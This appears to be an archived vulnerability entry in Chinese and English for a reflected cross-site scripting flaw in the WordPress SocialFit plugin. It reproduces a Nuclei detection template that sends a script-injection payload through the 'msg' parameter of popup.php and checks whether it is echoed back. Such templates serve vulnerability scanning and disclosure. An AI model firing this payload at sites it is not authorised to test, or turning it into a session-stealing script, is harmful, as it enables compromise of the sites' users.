---
title: 'wp-socialfit-xss: WordPress SocialFit - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress SocialFit
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-socialfit-xss.yaml
biupoc_url: https://poc.biu.life/ti/2iFEO543TiPhWmfZvuAp6HKusUyB7H6NbAC9z47WXjj_-kdQbjbt7uOvphYoJHNSG0H3E1Ceu_JnBFrxNoLD0l2KUZRXbJnO1220_jMijojL
references:
- https://www.exploit-db.com/exploits/37481
- https://github.com/ping-0day/templates/blob/main/wp-socialfit-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7644
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-socialfit-xss.yaml
---

# wp-socialfit-xss: WordPress SocialFit - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2iFEO543TiPhWmfZvuAp6HKusUyB7H6NbAC9z47WXjj_-kdQbjbt7uOvphYoJHNSG0H3E1Ceu_JnBFrxNoLD0l2KUZRXbJnO1220_jMijojL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress SocialFit
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress SocialFit is vulnerable to a cross-site scripting vulnerability via the 'msg' parameter because it fails to properly sanitize user-supplied input.

## PoC

```yaml
id: wp-socialfit-xss

info:
  name: WordPress SocialFit - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: |
    WordPress SocialFit is vulnerable to a cross-site scripting vulnerability via the 'msg' parameter because it fails to properly sanitize user-supplied input.
  reference:
    - https://www.exploit-db.com/exploits/37481
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/socialfit"
  tags: wordpress,wp,xss,wp-plugin,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/socialfit/popup.php?service=googleplus&msg=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '</script><script>alert(document.domain)</script>'

      - type: word
        part: body
        words:
          - '<title>Google+'
          - 'window.___gcfg'
        condition: or

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220222f43f10c47c2bb087e48e44e4e44b37266435079b712906716b1bafdb5fa53022100d150a51f42e9f6c8a4c594505d606972bb617f1108c9e8cafb09ebfc0a29bd66:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-socialfit-xss-wordpress-socialfit-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-socialfit-xss-wordpress-socialfit-cross-site-scripting.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/37481
- https://github.com/ping-0day/templates/blob/main/wp-socialfit-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7644
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-socialfit-xss.yaml
